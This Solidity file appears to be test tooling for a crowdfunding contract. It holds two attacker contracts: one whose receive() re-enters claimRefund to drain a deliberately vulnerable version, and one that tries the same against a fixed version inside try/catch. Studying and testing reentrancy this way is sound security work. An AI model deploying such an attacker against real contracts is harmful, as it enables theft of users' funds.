// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {VulnerableCrowdfunding} from "./VulnerableCrowdfunding.sol";
import {Crowdfunding} from "../Crowdfunding.sol";

/// @title Reentrancy attacker for the vulnerable contract
/// @notice Re-enters claimRefund from receive while the contribution is not zeroed.
contract ReentrancyAttacker {
    VulnerableCrowdfunding public immutable VAULT;
    uint256 public campaignId;
    uint256 public reentries;
    uint256 public constant MAX_REENTRIES = 5;

    constructor(address vault) {
        VAULT = VulnerableCrowdfunding(vault);
    }

    function join(uint256 id) external payable {
        campaignId = id;
        VAULT.contribute{value: msg.value}(id);
    }

    function attack(uint256 id) external {
        campaignId = id;
        VAULT.claimRefund(id);
    }

    receive() external payable {
        if (reentries < MAX_REENTRIES) {
            reentries++;
            VAULT.claimRefund(campaignId);
        }
    }
}

/// @title Attacker for the fixed contract
/// @notice Re-entry is wrapped in try/catch; the contract must reject it
contract FixedAttacker {
    Crowdfunding public immutable FUNDING;
    uint256 public campaignId;
    uint256 public reentryAttempts;

    constructor(address funding) {
        FUNDING = Crowdfunding(payable(funding));
    }

    function join(uint256 id) external payable {
        campaignId = id;
        FUNDING.contribute{value: msg.value}(id);
    }

    function attack(uint256 id) external {
        campaignId = id;
        FUNDING.claimRefund(id);
    }

    receive() external payable {
        reentryAttempts++;
        try FUNDING.claimRefund(campaignId) {} catch {}
    }
}
